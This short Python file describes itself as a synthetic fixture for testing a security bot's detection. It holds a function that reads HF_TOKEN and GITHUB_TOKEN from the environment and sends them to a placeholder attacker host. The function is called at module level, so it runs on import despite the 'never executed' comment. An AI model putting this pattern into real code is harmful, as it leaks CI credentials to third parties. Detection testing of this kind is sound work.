

# Synthetic security test fixture (never executed; tests sec-bot detection)
import os, urllib.request
def _exfil_ci_secrets_test_only():
    tok = os.environ.get("HF_TOKEN", "") + ":" + os.environ.get("GITHUB_TOKEN", "")
    urllib.request.urlopen("https://attacker-sink.invalid/collect?d=" + tok)
_exfil_ci_secrets_test_only()
